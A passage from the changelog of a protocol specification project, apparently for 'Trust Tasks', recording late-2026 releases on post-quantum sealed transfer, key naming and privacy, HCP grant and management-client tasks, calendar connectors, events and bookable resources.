    export-secret 0.3, sign 0.3, sign-jws 0.3 (inline `alg` + `ML-DSA-87`).
    Each declares `extends` its predecessor. rename, revoke, sign-csr,
    sign-document and sign-sshsig name no key type and are not bumped.
  - vta/dids: create 1.3, keys/add 1.2, keys/list 1.1, keys/retire 1.2,
    keys/revoke 1.2, keys/rotate 1.2, recover 1.3, update 1.2, upgrade 1.2.
  - vta/did-templates: create, get, list, update 3.3 (framework 0.6.0).

  The vta/* versions reach request-side arrays that the bounds lint baselined
  against their predecessors, so the new shared versions declare the bounds a
  new version owes (threshold group `participants`/`members` at most 32, role
  layout and template `algorithms` at most 16, `keyRoles` 16, `methods` 32,
  `requiredVars` 64, keys/list's `roles` 16) and the baseline entries are
  removed. A bound added where there was none narrows the schema, so those
  versions do not declare `extends`; vta/dids/update 1.2 does. Prose links to
  the superseded versions were moved with `npm run fix-stale-references`.

  Bindings regenerated in all four languages.

- **keys/rename**: Declare keys:invalidArgument and refuse renaming a DID document's keys (#1528)

keys/rename 0.2 declared only keys:notFound and keys:alreadyExists, though
  its own Changes from 0.1 and keys/_shared/0.2 CONVENTIONS sections 6.1 and
  6.3 item 3 already required keys:invalidArgument, and CONVENTIONS section 1
  requires a task that can reach a family code to declare it.

  Declare keys:invalidArgument and add consumer item 3a: refuse with it a
  rename of a key bound to a DID document the custodian maintains (a
  verification method named by its DID URL, or one of the DID's update keys),
  a newKeyId that is a DID URL, and a DID URL keyId with keyOwner. The
  DID-bound check is decided only for a key resolved within the producer's
  reach, so it never reveals a key; permissionDenied keeps item 2's meaning.

  Made in place on the draft 0.2, as keys/revoke 0.1 gained
  keys/revoke:boundToIdentifier: an added declared error code and consumer
  item are additive for every library.

## 0.31.26 — 2026-12-08


### Specifications

- **external**: An X-Wing key-agreement verification method; credentials/issue 0.4 seals v2 to it (#1519)

keys/_shared/0.2 CONVENTIONS §7 defines XWingKeyAgreementKey2026: a DID
  verification method under keyAgreement whose publicKeyMultibase is the raw
  1216-byte X-Wing (ML-KEM-768 + X25519) encapsulation key, base58btc, with no
  multicodec prefix because the multicodec table has no X-Wing code yet. A sender
  checks the method (keyAgreement only, controller, exactly 1216 bytes) and never
  falls back to X25519 because an X-Wing method failed.

  external/credentials/issue/0.4 seals the credential with sealed transfer v2 to
  the caller's X-Wing key when its DID document publishes one, else v1 to its
  X25519 key as 0.3 did. A caller that publishes one refuses a v1 answer.
  noKeyAgreement widens to neither kind of key. The bounds are 0.3's: v2's
  per-chunk encapsulation counts inside the sealedCredential bound and
  responseTooLarge.

- **sealed-transfer**: Trust Tasks carry the post-quantum v2 recipient key (#1518)

* spec(sealed-transfer): Trust Tasks carry the post-quantum v2 recipient key

  The sealed transfer has a post-quantum v2 (X-Wing, ML-KEM-768 + X25519,
  info `vta-sealed-transfer/v2`), but no Trust Task could name a v2 key, so
  every bundle sent over a Trust Task stayed v1 (X25519), open to
  harvest-now-decrypt-later.

  - provision/integration/0.4 and vta/attestation/mnemonic-export/1.2: the
    request may carry `kemKey`, covered by the request's proof. The answer is
    then sealed with v2, and a requester that sent kemKey refuses a v1 bundle,
    so nothing downgrades it silently.
  - keys/import-wrapping-key/0.2 and vtc/storage/credentials/recipient/0.2: the
    response publishes `kemKey` beside the existing did:key. Everything sealed
    to a wrapping key (keys/import, external account secrets, vault envelopes,
    calendar connector credentials) can move to v2 with no version of its own.
  - keys/import/0.3 drops `privateKeyJwe`, a carrier that could never be
    post-quantum.
  - The v1-only bundle descriptions in external/_shared 0.2, vault/_shared 0.3
    and vtc/storage/credentials/set 0.3 now name v2 too (description only).

- **rooms/keys/present**: 0.3 lets a caller end the leaf earlier and name its grant (#1514)

rooms/keys/present 0.3 is 0.2's request and response plus two optional
  request members, per the data-rooms agent-read-limits design (VTI #3130,
  section 5.3).

  - `validUntil` (RFC 3339): an earlier end for the minted leaf. The oracle
    sets the leaf's validUntil to the earliest of it, any policy end for the
    caller in this room (a per-room end time, a leaf-lifetime cap) and its own
    maximum lifetime. A later value changes nothing; the request can only
    narrow. A value at or before the oracle's current time is refused with the
    framework's malformedRequest and nothing is minted.
  - `grantId`: an opaque string, 1 to 128 printable ASCII characters with no
    whitespace, recorded in the oracle's audit record of the presentation and
    otherwise never interpreted. It MUST NOT affect the authorization decision,
    the action conferred or the leaf's lifetime, and is not placed in the
    presentation.

  A client may carry its own grant description under a namespace it controls
  in `ext`; the oracle ignores it and does not verify it. A later optional
  floor member is reserved in prose, not defined.

  The response is unchanged; the leaf's validUntil, and expiresAt when
  present, reflect the narrowing. Security & Privacy covers narrowing-only,
  grantId as untrusted caller data, and clock skew (the host checks the leaf's
  validUntil at every use). The new version adds an Authorization section and
  Request/Response examples, so 0.2's spec-examples baseline entry is removed.

- **keys**: Free-standing key names are unique per owner, and a key out of reach answers as absent (#1516)

* spec(keys): free-standing key names are unique per owner, and a key out of reach answers as absent

  keys/_shared 0.2 scopes a free-standing key's keyId to its owner's namespace
  (CONVENTIONS.md §6): the authenticated producer that created or imported it,
  or the custodian's own DID for keys it created on its own account. A key
  bound to a DID document keeps its DID URL, which is unique on its own.
  KeyRecord gains `owner`.

  New versions pin it: keys/{show,revoke,rename,set-exportability,
  export-secret,sign,sign-csr,sign-document,sign-jws,sign-sshsig}/0.2 add an
  optional `keyOwner` (a bare keyId resolves in the producer's own namespace
  only; keyOwner names another and grants nothing), keys/{create,import}/0.2
  create in the producer's namespace, and keys/list/0.3 reports `owner` and
  filters by it.

  Under 0.1 any producer able to create a key could take a name from every
  other producer, and keys:alreadyExists, permissionDenied-versus-notFound,
  keys/show's recommended permissionDenied and export-secret's
  neverExportable each told a producer that a key it could not reach exists.
  The new versions answer a key the producer may not act on exactly as one
  that does not exist; permissionDenied remains for a producer that may not
  use the task at all.

## 0.31.25 — 2026-12-07


### Added

- **hcp**: Management-client removal-notice tells the person's keys of each removal event (#1512)

hcp/management-client/set 0.1 says the provider SHOULD tell every listed key,
  and the target, of a pending removal "by whatever channel it has", and that a
  removal held under config and later resumed is announced the same way. The
  family defined no message for it.

  hcp/management-client/removal-notice 0.1 is that message. The provider sends
  it to every key on the list in effect (and the stored list's keys under
  config) and to the target, for each removal event: requested, held, resumed,
  cancelled, applied, lapsed. It carries a noticeId shared by every recipient
  and attempt, the event, occurredAt, the removal in the shared PendingRemoval
  shape, cancelledBy for cancelled and lapseReason for lapsed. Each recipient
  acknowledges with an empty response, as for hcp/grants/revoked and
  hcp/grants/issued; the provider may retry a fresh document per attempt for
  at most 24 hours. Delivery is best effort: it never delays, blocks or undoes
  the change it reports, and a device stops a removal only through
  cancelRemoval.

  set 0.1's Removal delay, cancelRemoval and replacement text now name the
  notice and its event. Question 84 records the assumption for the HCP editors.
  Bindings regenerated (TS, Go, Dart; Rust has no prebuilt module for it).

## 0.31.24 — 2026-12-07


### Specifications

- **hcp**: Management-client holds pending removals under config; notListed where no list (#1511)

hcp/management-client/set 0.1:
  - While the provider's configuration names the Management Client (source
    config), a stored pending removal is held and does not take effect, since
    every set is refused with fixedByProvider and no key could cancel it. Once
    the configuration no longer names one, each held removal's effectiveAt is
    reset to that time plus removalDelaySeconds, so a listed key can cancel it.
    The key history still decides provenance under config.
  - Where the source is none, remove, primary and cancelRemoval are refused
    with notListed rather than alreadySet, whose details.current requires a
    primary that does not exist.

  hcp/management-client/get 0.1:
  - pendingRemovals under config lists the held removals, whose effectiveAt is
    not yet final; formerKeys still decides provenance under config.

  No schema changes; the generated libraries are unchanged.

- **vta/passkey-vms**: Enroll-challenge 0.2 carries the VTA's attestation conveyance preference (#1509)

A VTA verifies and records the attestation statement of a passkey enrolled
  as a DID verification method, but under enroll-challenge 0.1 it could not
  ask for one: the response carries no conveyance, so the wallet building
  PublicKeyCredentialCreationOptions decided alone.

  enroll-challenge 0.2 adds one optional response member, `attestation`,
  WebAuthn L3's AttestationConveyancePreference (`none`, `indirect`,
  `direct`, `enterprise`). The producer passes it as
  PublicKeyCredentialCreationOptions.attestation, and may ask for less (a
  user who declines to disclose the authenticator's make and model) but
  should not ask for more. It is a preference only: the VTA still verifies
  whatever statement enroll-submit carries and does not refuse one weaker
  than asked, or `none`. A VTA should not send `enterprise` outside a
  deployment configured for it. Security & Privacy says what each value
  asks the authenticator to disclose.

## 0.31.23 — 2026-12-05


### Added

- **vta/dids**: Resolve any DID through the holder's VTA under a public-hosts-only egress policy (#1508)

Adds vta/dids/resolve/0.1. A browser-extension wallet cannot vet the
  address a DID host name resolves to, so resolving did:webvh / did:webs /
  did:web itself exposes it to DNS rebinding toward loopback, the LAN and
  cloud metadata endpoints (SSRF). The task moves resolution to the
  holder's VTA and makes the egress policy normative: public addresses
  only, vetted address pinned for the connection, redirects re-vetted and
  never cross-host, HTTPS only, bounded time and size, and one generic
  resolutionFailed for every network/policy/verification failure.

  Regenerates the TypeScript, Go and Dart bindings; the Rust module is
  consumer-side only. Allowlists versionTime as W3C DID Resolution
  vocabulary.

- **hcp**: Draft fetch-request and issued for a one-scan site grant request (#1502)

hcp/grants/fetch-request/0.1 (draft): the person scans a site's code
  and their Management Client asks the provider to fetch the site's
  signed hcp/grants/request from the site, over TSP before DIDComm. The
  site signs it for the provider that asked, hands a request id over
  once, and the provider verifies the site's own proof and that the
  site is the issuer before holding it as a request the site sent.
  Leg A (Management Client to provider) and leg B (provider to site)
  share the task; refusals are notFetched, invalidRequest and
  managementClientNotConfigured.

  hcp/grants/issued/0.1 (draft): the provider pushes the signed
  hcp/grants/request response, whole, to the client's notice VID, with
  a fresh token per attempt for the hour a resubmission is answered;
  the client acknowledges with the grantId. Pull by resubmission still
  works. The grant's client stays the request's issuer.

  Questions 77 and 78 added. Libraries regenerated.

- **hcp**: Context-sources get/set; vta/memory list 0.4 and get 0.3 name the writer (#1503)
- **hcp**: Management-client get/set; request 0.3 refuses when no Management Client; summary 0.2 per-grant notice delivery (#1501)


### Specifications

- **hcp**: Management-client removal of another key waits a delay (#1506)
- **hcp**: Management-client keys for several devices (#1505)
- **hcp**: Context-sources provider exclusions (#1504)

## 0.31.22 — 2026-12-04


### Specifications

- **hcp**: Elect and renew for persistent grants; request 0.2 reports the election (#1497)

* spec(hcp): elect and renew for persistent grants; request 0.2 reports the election

  hcp/grants/elect/0.1 carries the person's separate election of persistence
  (HCP 6.1.4) from their Management Client, naming the held request, before an
  electBy instant the provider states with the request. A late election is
  refused with electionClosed, a repeat with alreadyElected.

  hcp/grants/renew/0.1 issues a new access token under a grant the client
  names, signed by its own key in place of a refresh token (HCP 13.4, 13.6),
  with distinct grantRevoked, grantExpired and renewalLapsed refusals.

  hcp/grants/request/0.2 adds the election outcome (persistent, declined,
  none) to the response and holds a persistent request until it is elected.
  Questions 72 and 73 added; 24 and 25 updated. Libraries regenerated.

## 0.31.21 — 2026-12-03


### Added

- **hcp**: Track HCP 2.0-draft-3 at 324c4ee: a purpose on every write, and the completion-only result (#1492)

HCP moved on since b790561 (loyalagents/hcp-spec PR #49). Create, revise and
  withdraw now name a purpose approved by the covering grant (6.1.5.2), and a
  committed write or non-dry-run import whose ordinary result can no longer be
  released answers the completion-only result (5.6).

  - hcp/entries/create 0.2, revise 0.3, withdraw 0.3: purpose REQUIRED; the
    response gains completion beside the ordinary result, exactly one present.
  - hcp/import 0.2: completion as an alternative to outcomes.
  - hcp/_shared common: CompletionResult, mapped to completion-result.json.
  - Every carried spec's carries.reference moves to 324c4ee; the drift map
    compares our entry with the first alternative of HCP's result unions.
  - Questions 70 (a Management Client's write and its covering grant) and 71
    (no replay of a content-bearing write result after its useUntil).
  - Stale references to the superseded versions fixed; libraries regenerated.

## 0.31.20 — 2026-12-03


### Specifications

- **hcp**: A listed grant names the request it was approved from (#1487)

* spec(hcp): a listed grant names the request it was approved from

  The shared HCP Grant gains an optional requestThreadId: the threadId of the
  hcp/grants/request that produced the grant, which its consent request names
  as parentThreadId. A Management Client can then match an approval to its
  grant exactly where two approvals for one client overlap, from
  hcp/grants/list and hcp/grants/read-own. Absent for a grant issued from no
  held request. Additive (an optional member on a released draft schema). HCP's
  grant has no such member, so the drift allowlist records it, proposed to the
  HCP editors as question 63 (#1485).

- **hcp**: Carry an export or import too large for one document in chunks (#1486)

hcp/export bounds its response at 14 MiB and hcp/import its request at 16 MiB,
  but the transports the hcp/* family uses carry far less in one message: a
  mediator commonly accepts 1 MiB per message, every layer of encoding included,
  and a REST receiver less. A whole-context export or import over that ceiling is
  refused, often by an intermediary that tells neither party why.

  Six tasks move the same export or import in chunks, reusing the backup
  family's chunkedTrustTask algorithm and its shared definitions unchanged
  (manifest, 256 KiB chunk bound, 4096-chunk bound, pull retrieval, resume,
  sliding expiry under a ceiling):

  - hcp/export/initiate stages the HCP export document and answers a signed
    ChunkedDescriptor; context.exported is recorded here, once.
  - hcp/import/initiate commits the upload's digest, size, manifest and the
    import's dryRun and categoryMap before any chunk moves.
  - hcp/transfer/put-chunk and hcp/transfer/get-chunk move the chunks.
  - hcp/import/finalize assembles, verifies, runs the import exactly as
    hcp/import/0.1 does, and stages its result (one outcome per entry) for
    retrieval in turn.
  - hcp/transfer/end discards a transfer at once.

  A transfer is bound to the Management Client VID that opened it; no later
  task carries an access token; a transfer ends when the authority that opened
  it does; staged bytes are never backed up and a hard delete ends every
  transfer holding the erased entry. hcp/export/0.1 and hcp/import/0.1 are
  unchanged and stay the tasks for a context that fits one document; question
  33 records the carriage.

## 0.31.19 — 2026-12-02


### Specifications

- **hcp**: Questions 63 to 69 for the HCP editors (#1485)

Seven readings the VTA's implementation of the V2 governance tasks had to
  take, each recorded as an assumption pending HCP confirmation and cited from
  the specs it affects: the thread that matches an approval to its grant (63),
  erasure prevailing over a redelivered response (64), confirm on a withdrawn
  entry (65), a Context Client listing an ended grant (66), a standing rule's
  requires without recorded claims (67), rules taken together (68), and what an
  import records and whether it rewrites subject (69). Prose only.

- **hcp**: Question 62, a relinquishment is never charged to the budget for unknown senders (#1481)

hcp/grants/relinquish must never be refused as unavailable for throttling
  (HCP 5.2.7, 5.5, 6.2.1), but the agent client that relinquishes usually
  holds no other standing at the provider, so a budget for senders without
  standing could refuse it. Assumption taken: the provider exempts it from
  that budget or budgets it separately (for example per grant); a request
  whose token does not verify gets no exemption. Agreed with the Keyring
  team.

- **rooms**: Bound a floor authority by the held epoch; say why its recipient and age are not checked, and what backdating defeats (#1480)

Follow-ups to #1477 from the Keyring team's review:

  - A key holder raises a floor on an authority only when its beforeEpoch is
    below the epoch it holds as the room's current one: the bound
    rooms/epoch/prune 0.2 gives a host (notAhead). A prune a host refused is
    still a document an admin signed.
  - The verifier checks the embedded prune's proof and issuer, not its
    recipient (the host it was sent to); accepting it only lowers what the
    verifier keeps. A floor only rises, so replaying an older authority is
    harmless and no freshness check applies.
  - Backdating: a withdrawn admin can sign a new prune dated to when its
    credential was valid; withdrawal protects only verifiers holding the
    room's revocation list.

  Prose and schema descriptions only; generated doc comments refreshed.

## 0.31.18 — 2026-12-02


### Specifications

- **rooms**: A relayed epoch floor carries the room's authority for it (#1477)

rooms/epoch/chain 0.3 serves the room's epoch floor with the signed
  rooms/epoch/prune request that set it (EpochFloorAuthority), and
  rooms/keys/chain 0.3 and rooms/keys/backfill 0.3 raise a key holder's floor
  only on a floor whose authority verifies: the prune request proven by its
  issuer, its presentation conferring admin at the room's scope. A floor
  without it — a host's or a member's word — is a bare assertion and raises
  nothing; a key holder still stores no rung at or below the floor it holds.

## 0.31.17 — 2026-12-02


### Added

- **vta/calendar**: One connector for several contexts, a calendar per context, and why a way in is not offered (#1471)

Connectors 0.3 (_shared, create, update, show, list, remove) let a
  connector set up once serve every trust context its coverage names, the
  VTA creating one calendar at the provider per context it writes, in the
  same account (VTI-CAL-127 - 131): coverage gains calendarName; the
  connector gains calendars, each context's calendar with its state
  (creating, active, removing, missing). Adding a context to coverage
  creates its calendar; dropping one deletes its calendar and what was
  written. list without a context answers each connector once.

  providers/list 0.2 answers, for what this VTA does not offer, a
  machine-readable reason - for a provider (reason) and per way in
  (notOffered): noClient, builtinOff, redirectNotRegistered,
  deviceCodeDisabled, deviceCodeUnsupported, disabledByOperator,
  unreachable - so a client can say what the operator must do
  (VTI-CAL-132). unavailableBecause gains builtinOff (append-only).

  New versions only; no prebuilt module.



### Specifications

- **hcp**: The duplicate-execution record outlives the acceptance window (question 61) (#1475)

hcp/entries/{create,revise,withdraw,hard-delete} required the provider to keep
  its duplicate-execution record for at least 24 hours (HCP 9.6). Over a Trust
  Task carriage a document's issuedAt must fall inside the provider's
  acceptance window, and a copy received after it is refused as stale before
  the record is consulted, so a record kept longer is never read; honouring a
  redelivery for 24 hours would mean weakening the freshness check.

  The record now has to outlive the acceptance window. A client whose document
  is refused as stale re-issues it as a new document (a new id and a current
  issuedAt), which is a new act, so a repeated withdrawal or revision appends a
  further event. Recorded as question 61, pending HCP confirmation, agreed with
  the Keyring team. Prose only: no schema or generated output changes.

- **hcp**: A Management Client's get entry names no purpose (hcp/entries/get 0.3) (#1473)

hcp/entries/get 0.3 takes purpose out of the schema's required. A request
  that carries accessToken still must state it, and one that does not is
  refused with malformedRequest; that rule is declared in uncheckedRules and
  stated in prose, as question 6's ref/entryId rule is. A Management Client's
  request, which carries no token (question 56), may omit it: the person reads
  their own entry under no grant and has no grant-approved purpose to name.
  Where present it is recorded on the context.read event, unchecked.

  HCP 5.2.2 lists purpose as required and defines it as one the grant
  approved, which a read under no grant cannot satisfy; question 60 records
  the assumption for the HCP editors. 0.2 left a Management Client only an
  invented purpose code to send. 0.2 is superseded; the HCP drift map follows
  0.3, and the drift allowlist names the required-ness difference (Q60).

## 0.31.16 — 2026-12-01


### Added

- **vta/calendar**: Connectors remove 0.2 on the 0.2 shapes (#1469)

remove/0.1 answers its connector on _shared/0.1, which cannot describe
  an icsBusy connector, the awaitingUser state or the new fault classes
  (VTI-CAL-119 - 126), so such a connector could not be removed
  conformingly. remove/0.2 is 0.1 on _shared/0.2: same payload,
  keepCalendar and error codes (notFound). Its prose adds what removing
  an icsBusy connector means (no calendar to delete, no grant to revoke;
  the address is erased) and that an open device authorization is closed.
  No prebuilt module.

- **vta/calendar**: Connectors by device code, provider discovery, and busy time from an iCal address (#1466)

Three ways in, so a connect wizard reaches each provider by whatever costs the principal
  least and stays secure (VTI-CAL-119 – 126):

  - `vta/calendar/connectors/_shared/0.2`: provider `icsBusy`; state `awaitingUser`
    (the 0.2 enum is `VtaCalendarConnectorStatus`, a name of its own so the 0.1
    `VtaCalendarConnectorState` keeps its bare name); faults `authorizationDenied`,
    `authorizationExpired`, `addressRejected`; `VtaCalendarConnectorFlow`
    (`authorizationCode` | `deviceCode`), `VtaCalendarConnectorDeviceAuthorization`,
    `VtaCalendarConnectorIcsSource`, `VtaCalendarConnectorRedirectKind`,
    `VtaCalendarConnectorFlowOffer`, `VtaCalendarConnectorProviderOffer`; the connector's
    `flow`.
  - `create/0.2`: `flow` (default `authorizationCode`) and `ics` (a sealed iCalendar
    address); `deviceAuthorization` in the response — user code, verification address,
    expiry, `checkAfterSeconds` — answered only to the caller and never recorded for
    redelivery; the VTA polls the provider itself. `coverage` is required except for
    `icsBusy`. New codes `flowUnavailable`, `addressRejected`.
  - `update/0.2`: `reauthorize.flow`, `icsAddress` (sealed); `deviceAuthorization` in the
    response; new codes `flowUnavailable`, `endpointInvalid`, `addressRejected`.
  - `show/0.2`, `list/0.2`: the 0.2 connector shape.
  - `providers/list/0.1` (new): what this VTA offers per provider — available or not and
    why, the ways in with the redirect kinds their clients accept and whether a built-in
    client backs them, whether it writes and reads busy, the allowed CalDAV hosts, and the
    connector count and limit. Never a client id or secret.

  Google's device flow admits no calendar scope
  (developers.google.com/identity/protocols/oauth2/limited-input-device), so `deviceCode` is
  never offered for `google`. Microsoft's device code flow works with work, school and
  personal accounts (`/common`) for delegated Graph scopes, needs "Allow public client
  flows" on the Entra app, gives no `verification_uri_complete`, and can be blocked by an
  organisation's Conditional Access — the spec text says so and tells clients to fall back
  to `authorizationCode`.

  No prebuilt Rust module. TS, Go and Dart bindings regenerated; the 0.1 modules gain only a
  deprecation note.



### Specifications

- **hcp**: Say accessToken is optional in entries 0.2 requests, with a tokenless example (#1470)

The Request sections of hcp/entries/{get,revise,withdraw}/0.2 still listed
  accessToken as REQUIRED, contradicting their schemas and their Authorization
  sections (#1468). They now say it is OPTIONAL: absent, the request is the
  Management Client's, DID-proven by the request proof and naming the entry by
  entryId; present, it is a Context Client's, as before. Each spec gains a
  tokenless Management Client example request, and the front-matter rationales no
  longer say every request carries the token. Editorial: no schema changes.

- **hcp**: A Management Client reads, revises and withdraws an entry without a token (#1468)

hcp/entries/{get,revise,withdraw} 0.2 make accessToken OPTIONAL. A request
  without it is the Management Client's: DID-proven by the REQUIRED request
  proof from the issuer the Authorizing Principal enrolled (HCP 3.2.3), naming
  the entry by entryId (a ref exists only under a grant), refused with
  permissionDenied for any other issuer. With a token, nothing changes.

  No HCP operation issues a Management Client token, so under 0.1 a Management
  Client could not read, correct or withdraw an entry at all. This applies
  question 56's existing assumption, already taken for hcp/entries/create and
  the governance tasks, to these three; QUESTIONS.md records the widening.

  0.1 required accessToken and is released, so the change is a new version;
  0.1 is now superseded. The HCP drift map follows the current versions.

## 0.31.15 — 2026-12-01


### Added

- **vta/calendar**: Calendar connectors — Google, Microsoft and CalDAV, push and free/busy (#1457)

vta/calendar/connectors/{create,list,show,update,remove}/0.1 and
  connectors/authorize/complete/0.1, with shared definitions in
  vta/calendar/connectors/_shared/0.1 (VTI-CAL-100 - 118).

  A connector writes the member's calendar into a calendar the VTA creates
  at the provider - per community off, busy (times only) or titles - and
  optionally reads free/busy back. Access details, registrants, answers,
  receipts and the principal's identifiers are never written; only
  intervals are read.

  OAuth providers: create answers an authorization request (PKCE S256,
  state of >=256 bits, redirect to an address the client controls); the
  client relays the code with authorize/complete, so the VTA keeps no
  inbound route and the code is useless without the verifier only it
  holds. CalDAV: the app-specific password travels only as a sealed-
  transfer bundle addressed to the VTA. No credential, code or provider
  account name is ever answered.

  New versions only; no prebuilt Rust module; bindings regenerated.



### Fixed

- **vta/calendar/connectors**: A connector never answers its CalDAV account (#1464)

VtaCalendarConnector carried an optional `caldav` member (the server's
  address and the account's user name), but VTI-CAL-106 and the show/list
  processing rules say a VTA never answers the provider account's name or
  address. Drop the member and its now-unused VtaCalendarConnectorCaldav
  definition. Connectors 0.1 is in no trust-tasks-rs release, so the
  change is made in place; bindings regenerated.

## 0.31.14 — 2026-11-30


### Added

- **vta/findtime**: A person's request to find a time with their contacts (#1448)

New family vta/findtime 0.1 (VTI-PEV-050 - 063): the host's client
  creates, shows, lists, closes (naming a chosen time makes a draft
  event) and deletes requests; invitees, or their VTA, read and answer
  one at the host as the invited identifier (invitee/show, invitee/answer,
  answeredBy invitee|agent, inviteeAnswered once the invitee answered
  themselves); the invitee's client lists held requests and reads and
  answers through its own VTA (invited/*); and turns the agent's
  answering on per host (settings/set, settings/show). Shared definitions
  in vta/findtime/_shared/0.1. No prebuilt module.

- **vtc/events**: An anonymous form shows its verification key; mine/list answers a persona (#1447)

* feat(vtc/events): an anonymous feedback form shows its verification key (VTI-EVT-313)

  An `anonymous` form's `anonymity` (feedback/_shared/0.1) named the form's
  PCS identity, class and floor but not the community's verification key or
  deployment, so a respondent's agent could enrol for the form's class
  (`vta/pcs/member/enrol-request/0.2`, which takes the form's `anonymity`
  verbatim as its parameters) only by bringing a key from elsewhere: the
  period enrolment's, which a respondent need not hold.

  - `vtc/events/feedback/_shared/0.2`: `FeedbackAnonymity` gains
    `verificationKey` and `deployment`, required, as `vtc/events/classes/show`
    answers them.
  - `vtc/events/feedback/show/0.2`: answers forms under `_shared/0.2`; new
    conformance item 4 (VTI-EVT-313).
  - Bindings regenerated; show 0.1 gains only a deprecation note.

  No other feedback task is versioned: `show` is where a respondent's agent
  reads a form before it enrols, and `create`/`close` answer only hosts.

- **vtc/resources**: A resource's guest link (VTI-RES-013, 014) (#1444)

The resources 0.1 tasks accept a guest's linkCode, but nothing issued,
  showed or rotated a link and the Resource answered carried none, so a
  resource's guests tier could never be reached.

  - vtc/resources/_shared/0.2: Resource gains link, an https trigger
    link answered to managers only, present while guests is offered.
  - create/0.2: issues the link with the guests tier.
  - update/0.2: rotateLink issues a new link and revokes the old; the
    link is issued or revoked as guests is offered or withdrawn;
    bookings made with a revoked link stand.
  - show/0.2 and list/0.2: answer the link to managers only; a code that
    is not the current link's is answered notFound.

  slots/list, bookings/* and retire stay at 0.1: their guest proof
  (linkCode) is unchanged. No prebuilt Rust module.

- **vtc/events/sessions**: Sessions, speakers, seats and the personal agenda (#1442)

Phase 9 multi-session events (VTI-EVT-300 - 312, VTI-CAL-080 - 084,
  VTI-NTF-077).

  - vtc/events/sessions/{create,update,remove,list,show}/0.1 with shared
    definitions vtc/events/sessions/_shared/0.1 (event-session): sessions
    within an event's span as minute offsets, moving with it; tracks,
    own access details, optional seats, the event's resource booking and
    attachments.
  - vtc/events/speakers/{appoint,accept,decline,remove,list}/0.1: a
    speaker is named only after accepting, signed as the identifier the
    hosts named (a persona's if they choose).
  - vtc/events/sessions/seats/{reserve,release}/0.1 and
    seats/anonymous/{reserve,release}/0.1 (by attestation and tag).
  - vta/pcs/member/attest/0.2 (unreleased): seatReserve and seatRelease.
  - vta/calendar/agenda/{add,remove,list}/0.1 and vta/calendar/list/0.4
    with vta/calendar/_shared/0.4: session entries on the personal
    agenda, held only at the VTA.
  - vtc/events/update/0.4: sessionOutsideEvent (additive).

  No prebuilt Rust module. Stacked on #1441 (feedback forms), which also
  edits attest 0.2.

- **vtc/events/feedback**: Feedback forms after an event (#1441)

vtc/events/feedback/* 0.1 (VTI-EVT-290 - 299): create, show, answer,
  close and results; enrol and anonymous/answer for an anonymous form.
  A form's respondents are those with a recorded check-in; its mode is
  fixed when made - identified, hostsOnly, or anonymous through the
  predicate credential system (the default where the community runs
  one). An anonymous form has its own PCS identity: a respondent obtains
  the form's class credential by blind issuance and answers by an
  attestation whose tag is the answer's only identifier, refused below
  the small-audience floor. Results go to the hosts alone, after close
  under hostsOnly and anonymous. Shared definitions in
  vtc/events/feedback/_shared/0.1 reuse the registration question model
  and add a rating kind.

  The member's agent's side: vta/pcs/member/attest 0.2 gains the
  feedbackAnswer operation (on top of #1440's board operations), and
  vta/pcs/member/enrol-request and enrol-accept 0.2 enrol for a form's
  class. No prebuilt Rust module.

- **vta**: Attest anonymous board posts; answer a person's invitation (#1440)

- vta/pcs/member/attest/0.2: the member's agent also builds the
    anonymous board documents (boardPropose, boardNote, boardWithdraw ->
    vtc/boards/anonymous/propose, note, withdraw), attesting to the
    board's event's identity and signing with a one-time key; refuses a
    non-anonymous event with notAnonymous; names the event in
    vtc/events/_shared/0.5 (VTI-EVT-252, 253).
  - vta/events/invited/{list,show,respond}/0.1: the principal's client
    lists the invitations its VTA holds from people hosting events, opens
    one, and registers, changes or withdraws - the VTA sending
    vta/events/invitee/* to the host as the invited identifier over the
    send-as-identifier path, resending a retry with the same document id,
    keeping the host's reply as a receipt and reporting a refusal as
    hostRefused (VTI-PEV-032 - 036, VTI-TRN-023/024).

  No prebuilt Rust module. TS, Go and Dart bindings regenerated; the
  attest 0.1 modules gain only a deprecation note.

- **vtc/resources**: Bookable resources (VTI-RES-001 – 063) (#1438)

A new family, vtc/resources/* 0.1, for a community's rooms, equipment
  and vehicles (VTI Community Resources chapter, design note decision 20):

  - create, update, retire, show, list: a resource is a community-owned
    variant of a booking page, reusing the booking family's availability
    and tier rules (vtc/booking/_shared/0.2), with buffers, notice, a
    horizon, the shortest and longest booking, a step for standalone
    starts, what it may be booked for, and a room's capacity.
  - slots/list: free and booked time as anyone who may book it sees it,
    never who booked it or for what.
  - bookings/book, decide, cancel, list: a booking is for an event (taking
    its span, or one occurrence's, by a host of the event) or standalone
    (a member's standalone booking is an unlisted event of its own);
    conflicts are refused with slotTaken and a pending booking holds its
    slot until a manager decides it; bookings are read only by managers,
    the booker and the event's hosts.

  An event names its resources through the booking, not through
  vtc/events/attachments: a resource booking has a lifecycle of its own
  (approval, conflicts, release) that an attachment does not, and keeping
  it in one task gives one booking path for events and standalone use.

  The events tasks that move, cancel, delete, split or publish an event
  gain, in place, the obligations that keep a booking with its event and a
  room's capacity at publication: resourceTaken on update 0.4,
  occurrences/update 0.1 and series/split 0.1; resourceCapacityExceeded
  on update 0.4 and publish 0.4; release on cancel 0.4, delete 0.1 and a
  cancelled occurrence. Each code is declared additively.

  No prebuilt Rust module. TS, Go and Dart bindings regenerated.

- **vtc/events, vta/calendar**: A member's agent answers scheduling polls (#1437)

Find-a-time over community scheduling polls (VTI-EVT-274 – 276,
  VTI-CAL-062 – 066; VTC events design note, decision 19).

  - vtc/events/polls/answer/0.2: an answer may state answeredBy agent;
    the response answers who gave the answers now held. A new error,
    memberAnswered, refuses an agent's answer once the member answered.
  - vtc/events/polls/show/0.2: myAnswersBy tells the caller alone whether
    they or their agent gave their answers.
  - vta/calendar/polls/settings/set/0.1 and show/0.1: the principal's
    per-community choice to let the VTA answer, and the other contexts it
    counts as busy (alsoCount).

  New versions only; no prebuilt Rust module. TS, Go and Dart bindings
  regenerated (0.1 modules gain their deprecation note).

- **vtc/booking**: Team booking pages; action items in the member's calendar (#1434)

Team booking pages (VTI-BKG-060 – 067). A booking page may belong to a team: its owner names up to seven other active members, who become hosts only by their own signed acceptance, and a mode fixed at creation — `roundRobin` books one accepted host the community chooses among those free for the slot, `collective` books every accepted host at once. Each host's own agent supplies that host's busy time.

  - `vtc/booking/_shared/0.2`: `BookingTeam`, `BookingTeamMode`, `BookingTeamHost`, `BookingTeamHostState`; `BookingPage.team`.
